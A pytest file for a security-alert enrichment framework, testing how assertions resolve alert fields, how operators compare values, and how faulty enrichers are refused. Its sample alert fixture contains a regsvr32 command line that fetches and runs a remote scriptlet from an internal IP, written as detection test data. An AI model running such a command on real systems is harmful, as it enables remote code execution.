"""Tests for the enricher framework and the assertion evaluator (step 2.6).

Two things are being tested. The evaluator: does an assertion mean exactly one
thing, including in the awkward cases (a missing field, a list-valued field, a
number written as a string)? And the framework: does it actually refuse a bad
enricher, rather than trusting it?
"""

from __future__ import annotations

from datetime import datetime, timezone

import pytest

from corpus.models import Alert
from enrich import base, canon, evaluate, paths
from enrich.base import EnricherContext, context_for
from enrich.evaluate import NOT_FOUND, EmptyReferenceStore, Resolution, evaluate as ev, resolve
from enrich.models import (
    ALERT_INPUT,
    Assertion,
    EvidenceKind,
    EvidenceSource,
    Operator,
    SafeAlert,
)


def read_alerts(path):
    return [Alert.model_validate_json(line) for line in
            path.read_text(encoding="utf-8").splitlines() if line.strip()]


def corpus_alerts():
    return read_alerts(paths.ALERTS_REAL) + read_alerts(paths.ALERTS_LOOKALIKE)


class FakeRefs:
    """A reference store with one namespace, for testing ref.* subjects."""

    DATA = {"attack": {("T1218_010", "name"): "System Binary Proxy Execution: Regsvr32"}}

    def lookup(self, namespace, path):
        table = self.DATA.get(namespace)
        if table is None or path not in table:
            return NOT_FOUND
        return Resolution(table[path], True)

    def input_path(self, namespace):
        if namespace not in self.DATA:
            raise KeyError(namespace)
        return f"data/reference/{namespace}.json"

    def namespaces(self):
        return tuple(self.DATA)


def a_safe_alert(**overrides) -> SafeAlert:
    fields = {
        "alert_id": "A-000000000001",
        "rule": {"rule_id": "r1", "title": "Something Fired", "level": "medium",
                 "tags": ("attack.stealth", "attack.t1218.010")},
        "timestamp": datetime(2020, 7, 22, 3, 27, 53, tzinfo=timezone.utc),
        "host": "WORKSTATION5.example.local",
        "user": "EXAMPLE\\someone",
        "event": {"Image": "C:\\Windows\\System32\\regsvr32.exe", "ProcessId": "9384",
                  "CommandLine": "regsvr32.exe /s /i:http://10.10.10.5/x.sct scrobj.dll"},
    }
    fields.update(overrides)
    return SafeAlert(**fields)


def a_context(**overrides) -> EnricherContext:
    from enrich.fields import FieldReport
    empty = FieldReport((), (), (), (), (), ())
    return EnricherContext(alert=a_safe_alert(), field_report=empty,
                           refs=overrides.pop("refs", FakeRefs()), **overrides)


def assertion(subject, operator, value=None) -> Assertion:
    return Assertion(subject=subject, operator=operator, value=value)


# --------------------------------------------------------------------------- #
# Resolution
# --------------------------------------------------------------------------- #

@pytest.mark.parametrize("subject,expected", [
    ("alert.host", "WORKSTATION5.example.local"),
    ("alert.alert_id", "A-000000000001"),
    ("alert.rule.title", "Something Fired"),
    ("alert.event.Image", "C:\\Windows\\System32\\regsvr32.exe"),
    ("alert.rule.tags.0", "attack.stealth"),
])
def test_resolve_finds_alert_values(subject, expected):
    found = resolve(subject, a_safe_alert(), EmptyReferenceStore())
    assert found.found and found.value == expected


@pytest.mark.parametrize("subject", [
    "alert.event.NoSuchField",
    "alert.rule.nonsense",
    "alert.rule.tags.9",
    "alert.nothing",
    "unknown.root",
])
def test_resolve_reports_not_found(subject):
    assert resolve(subject, a_safe_alert(), EmptyReferenceStore()) == NOT_FOUND


def test_resolve_reaches_reference_data():
    found = resolve("ref.attack.T1218_010.name", a_safe_alert(), FakeRefs())
    assert found.found and found.value.startswith("System Binary Proxy Execution")


def test_reference_lookup_misses_are_not_found():
    assert resolve("ref.attack.T9999_000.name", a_safe_alert(), FakeRefs()) == NOT_FOUND
    assert resolve("ref.other.thing", a_safe_alert(), FakeRefs()) == NOT_FOUND


@pytest.mark.parametrize("value,expected", [
    (True, "true"), (False, "false"), (None, ""), (9384, "9384"), ("x", "x"), (1.5, "1.5"),
])
def test_text_form_is_declared(value, expected):
    assert evaluate.text(value) == expected


# --------------------------------------------------------------------------- #
# Operators
# --------------------------------------------------------------------------- #

def test_equals_and_its_case_insensitive_form():
    alert = a_safe_alert()
    assert ev(assertion("alert.event.Image", Operator.EQUALS,
                        "C:\\Windows\\System32\\regsvr32.exe"), alert, FakeRefs()).ok
    assert not ev(assertion("alert.event.Image", Operator.EQUALS,
                            "c:\\windows\\system32\\regsvr32.exe"), alert, FakeRefs()).ok
    assert ev(assertion("alert.event.Image", Operator.EQUALS_CI,
                        "c:\\windows\\system32\\regsvr32.exe"), alert, FakeRefs()).ok


def test_contains_and_matches():
    alert = a_safe_alert()
    assert ev(assertion("alert.event.CommandLine", Operator.CONTAINS, "scrobj.dll"),
              alert, FakeRefs()).ok
    assert ev(assertion("alert.event.CommandLine", Operator.CONTAINS_CI, "SCROBJ.DLL"),
              alert, FakeRefs()).ok
    assert ev(assertion("alert.event.CommandLine", Operator.MATCHES, r"https?://[\d.]+"),
              alert, FakeRefs()).ok
    assert not ev(assertion("alert.event.CommandLine", Operator.MATCHES, r"^powershell"),
                  alert, FakeRefs()).ok


def test_in_and_not_in():
    alert = a_safe_alert()
    assert ev(assertion("alert.rule.level", Operator.IN, ("medium", "high")),
              alert, FakeRefs()).ok
    assert ev(assertion("alert.rule.level", Operator.NOT_IN, ("low", "critical")),
              alert, FakeRefs()).ok


def test_numbers_written_as_strings_still_compare():
    alert = a_safe_alert()
    assert ev(assertion("alert.event.ProcessId", Operator.GREATER_THAN, 1000),
              alert, FakeRefs()).ok
    assert not ev(assertion("alert.event.ProcessId", Operator.LESS_THAN, 1000),
                  alert, FakeRefs()).ok


def test_a_non_numeric_subject_fails_a_numeric_operator_with_a_reason():
    verdict = ev(assertion("alert.event.Image", Operator.GREATER_THAN, 5),
                 a_safe_alert(), FakeRefs())
    assert not verdict.ok and "not a number" in verdict.detail


def test_present_and_absent():
    alert = a_safe_alert()
    assert ev(assertion("alert.event.Image", Operator.PRESENT), alert, FakeRefs()).ok
    assert ev(assertion("alert.event.TargetFilename", Operator.ABSENT), alert, FakeRefs()).ok
    assert not ev(assertion("alert.event.TargetFilename", Operator.PRESENT),
                  alert, FakeRefs()).ok


def test_a_present_but_empty_value_is_absent():
    alert = a_safe_alert(event={"Image": "x.exe", "Domain": "   "})
    assert ev(assertion("alert.event.Domain", Operator.ABSENT), alert, FakeRefs()).ok
    assert not ev(assertion("alert.event.Domain", Operator.PRESENT), alert, FakeRefs()).ok


def test_no_vacuous_truth_on_a_missing_subject():
    """not_contains against a field this event lacks must be FALSE. Otherwise an
    enricher could pile up true assertions about fields that were never there."""
    verdict = ev(assertion("alert.event.TargetFilename", Operator.NOT_CONTAINS, "temp"),
                 a_safe_alert(), FakeRefs())
    assert not verdict.ok
    assert "absent operator" in verdict.detail


def test_list_valued_fields_compare_by_membership():
    alert = a_safe_alert()
    assert ev(assertion("alert.rule.tags", Operator.CONTAINS, "attack.t1218.010"),
              alert, FakeRefs()).ok
    assert ev(assertion("alert.rule.tags", Operator.NOT_CONTAINS, "attack.t1003"),
              alert, FakeRefs()).ok
    assert ev(assertion("alert.rule.tags", Operator.MATCHES, r"^attack\.t\d{4}"),
              alert, FakeRefs()).ok
    assert ev(assertion("alert.rule.tags", Operator.PRESENT), alert, FakeRefs()).ok


def test_an_operator_that_cannot_apply_to_a_list_says_so():
    verdict = ev(assertion("alert.rule.tags", Operator.EQUALS, "attack.stealth"),
                 a_safe_alert(), FakeRefs())
    assert not verdict.ok and "list" in verdict.detail


def test_failures_explains_each_broken_assertion():
    reasons = evaluate.failures(
        (assertion("alert.host", Operator.EQUALS, "wrong-host"),
         assertion("alert.event.Image", Operator.PRESENT)),
        a_safe_alert(), FakeRefs())
    assert len(reasons) == 1 and "alert.host" in reasons[0]


# --------------------------------------------------------------------------- #
# Enrichers
# --------------------------------------------------------------------------- #

class HostEnricher(base.Enricher):
    name = "host_probe"
    version = 1
    kinds = frozenset({EvidenceKind.HOST_CONTEXT})

    def produce(self, ctx):
        yield self.emit(ctx, EvidenceKind.HOST_CONTEXT,
                        f"The activity was recorded on host {ctx.alert.host}.",
                        [assertion("alert.host", Operator.EQUALS, ctx.alert.host)])


class TechniqueEnricher(base.Enricher):
    name = "technique_probe"
    version = 2
    kinds = frozenset({EvidenceKind.TECHNIQUE})
    requires = ("attack",)

    def produce(self, ctx):
        yield self.emit(ctx, EvidenceKind.TECHNIQUE,
                        "ATT&CK technique T1218.010 is named in the rule's tags.",
                        [assertion("ref.attack.T1218_010.name", Operator.CONTAINS, "Regsvr32")],
                        namespaces=("attack",))


def test_a_well_behaved_enricher_is_accepted():
    result = base.run_one(HostEnricher(), a_context())
    assert result.ok and len(result.candidates) == 1
    candidate = result.candidates[0]
    assert candidate.source.enricher == "host_probe"
    assert candidate.source.inputs == (ALERT_INPUT,)


def test_reference_namespaces_become_declared_inputs():
    result = base.run_one(TechniqueEnricher(), a_context())
    assert result.ok
    assert result.candidates[0].source.inputs == (ALERT_INPUT, "data/reference/attack.json")
    assert result.candidates[0].source.enricher_version == 2


def test_a_missing_reference_namespace_stops_the_enricher_cleanly():
    result = base.run_one(TechniqueEnricher(), a_context(refs=EmptyReferenceStore()))
    assert not result.ok and result.candidates == ()
    assert "requires reference namespace" in result.problems[0]


class UndeclaredKindEnricher(HostEnricher):
    name = "undeclared_kind"
    kinds = frozenset({EvidenceKind.PREVALENCE})


def test_emitting_an_undeclared_kind_is_refused():
    result = base.run_one(UndeclaredKindEnricher(), a_context())
    assert not result.ok and "does not declare" in result.problems[0]


class FalseAssertionEnricher(base.Enricher):
    name = "false_assertion"
    kinds = frozenset({EvidenceKind.HOST_CONTEXT})

    def produce(self, ctx):
        yield self.emit(ctx, EvidenceKind.HOST_CONTEXT,
                        "A statement that the assertions do not support.",
                        [assertion("alert.host", Operator.EQUALS, "some-other-host")])
        yield self.emit(ctx, EvidenceKind.HOST_CONTEXT,
                        "A second statement, this one perfectly true.",
                        [assertion("alert.host", Operator.PRESENT)])


def test_one_false_assertion_discards_the_whole_enricher():
    """Partial acceptance would make the bundle depend on where the fault was."""
    result = base.run_one(FalseAssertionEnricher(), a_context())
    assert not result.ok
    assert result.candidates == ()
    assert "does not hold" in result.problems[0]


class DroppedFieldEnricher(base.Enricher):
    name = "dropped_field"
    kinds = frozenset({EvidenceKind.PROCESS_IDENTITY})

    def produce(self, ctx):
        yield self.emit(ctx, EvidenceKind.PROCESS_IDENTITY,
                        "This asserts on a field the model will never see.",
                        [assertion("alert.event.ProcessGuid", Operator.PRESENT)])


def test_asserting_on_a_dropped_field_is_refused():
    result = base.run_one(DroppedFieldEnricher(), a_context())
    assert not result.ok
    assert any("field policy drops" in problem for problem in result.problems)


class UnstableEnricher(base.Enricher):
    name = "unstable"
    kinds = frozenset({EvidenceKind.HOST_CONTEXT})

    def __init__(self):
        self.calls = 0

    def produce(self, ctx):
        self.calls += 1
        yield self.emit(ctx, EvidenceKind.HOST_CONTEXT,
                        f"This statement changes on every run, call {self.calls}.",
                        [assertion("alert.host", Operator.PRESENT)])


def test_a_non_deterministic_enricher_is_caught():
    result = base.run_one(UnstableEnricher(), a_context())
    assert not result.ok and "not deterministic" in result.problems[0]


class ExplodingEnricher(base.Enricher):
    name = "exploding"
    kinds = frozenset({EvidenceKind.HOST_CONTEXT})

    def produce(self, ctx):
        raise RuntimeError("something went wrong in here")


def test_an_exception_is_isolated_and_reported():
    report = base.run_all([ExplodingEnricher(), HostEnricher()], a_context())
    assert not report.ok
    assert "RuntimeError" in report.problems[0]
    # The healthy enricher still ran.
    assert len(report.candidates) == 1
    assert report.by_enricher() == {"exploding": 0, "host_probe": 1}


def test_two_enrichers_with_the_same_name_are_rejected():
    with pytest.raises(ValueError, match="share a name"):
        base.run_all([HostEnricher(), HostEnricher()], a_context())


def test_run_all_collects_from_every_enricher():
    report = base.run_all([HostEnricher(), TechniqueEnricher()], a_context())
    assert report.ok and len(report.candidates) == 2
    assert report.problems == ()


# --------------------------------------------------------------------------- #
# Context construction
# --------------------------------------------------------------------------- #

def test_context_for_applies_the_field_policy():
    alert = read_alerts(paths.ALERTS_REAL)[0]
    ctx = context_for(alert)
    assert "ProcessGuid" in alert.event           # present in the raw event
    assert "ProcessGuid" not in ctx.alert.event   # gone from what an enricher sees
    assert "ProcessGuid" in ctx.field_report.dropped
    assert ctx.alert.alert_id == alert.alert_id


def test_context_helpers():
    ctx = a_context()
    assert ctx.field("Image").endswith("regsvr32.exe")
    assert ctx.field("NoSuchField") is None
    assert ctx.has("Image", "CommandLine")
    assert not ctx.has("Image", "TargetFilename")


def test_the_registry_is_a_fixed_tuple_with_unique_names():
    """Fixed rather than discovered by scanning the package: a registry that depends
    on directory listing order is a reproducibility bug waiting to happen."""
    from enrich import enrichers

    registered = enrichers.all_enrichers()
    assert isinstance(registered, tuple) and registered
    names = enrichers.names()
    assert len(set(names)) == len(names), f"duplicate enricher name in {names}"
    for enricher in registered:
        assert enricher.kinds, f"{enricher.name} declares no kinds"
        assert enricher.version >= 1
    # run_all refuses a registry with a repeated name, so this must never raise.
    assert base._duplicate_names(registered) == []


# --------------------------------------------------------------------------- #
# Against the real corpus
# --------------------------------------------------------------------------- #

def test_a_real_enricher_runs_over_every_corpus_alert():
    enricher = HostEnricher()
    hashes = set()
    for alert in corpus_alerts():
        ctx = context_for(alert)
        result = base.run_one(enricher, ctx)
        assert result.ok, f"{alert.alert_id}: {result.problems}"
        assert len(result.candidates) == 1
        bundle = canon.build_bundle(ctx.alert, result.candidates)
        hashes.add(canon.bundle_hash(bundle))
    assert len(hashes) == len(corpus_alerts())


def test_every_alert_survives_the_field_policy_with_a_usable_event():
    for alert in corpus_alerts():
        ctx = context_for(alert)
        assert ctx.alert.event, f"{alert.alert_id} filtered down to nothing"
        assert ctx.field_report.unknown == ()


def test_a_dot_is_only_a_path_separator():
    """An ATT&CK sub-technique id contains a dot, so reference keys write it as an
    underscore. Addressing it the other way must simply not resolve, rather than
    half-working."""
    alert = a_safe_alert()
    assert resolve("ref.attack.T1218_010.name", alert, FakeRefs()).found
    assert resolve("ref.attack.T1218.010.name", alert, FakeRefs()) == NOT_FOUND
